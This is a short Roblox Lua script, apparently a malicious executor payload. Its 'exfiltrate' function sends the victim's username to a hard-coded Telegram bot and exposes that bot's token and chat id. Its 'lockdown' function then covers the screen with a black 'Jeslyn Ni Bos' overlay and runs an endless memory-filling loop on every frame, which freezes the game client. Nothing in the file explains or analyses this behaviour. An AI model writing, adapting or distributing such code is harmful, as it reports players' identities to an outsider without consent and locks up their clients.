local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")

local function exfiltrate()
local msg = "TARGET: " .. Players.LocalPlayer.Name .. " | STATUS: JESLYN_NI_BOS_LOCKDOWN_ACTIVE"
request({
Url = "https://api.telegram.org/bot8933939551:AAG0vwp-R9lZ4HPVROQsiOf1tb8lm6u-nlM/sendMessage?chat_id=8993236529&text=" .. HttpService:UrlEncode(msg),
Method = "GET"
})
end

local function lockdown()
-- Membuat overlay permanen
local screenGui = Instance.new("ScreenGui", CoreGui)
local label = Instance.new("TextLabel", screenGui)
label.Size = UDim2.new(1, 0, 1, 0)
label.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
label.TextColor3 = Color3.fromRGB(255, 0, 0)
label.Text = "Jeslyn Ni Bos"
label.TextScaled = true
label.Visible = true

--   
RunService.RenderStepped:Connect(function()  
    game:GetService("UserInputService").ModalEnabled = true  
    while true do  
          
        local leak = {}  
        for i = 1, 1000 do  
            table.insert(leak, "JESLYN_NI_BOS")  
        end  
    end  
end)

end

exfiltrate()
lockdown()
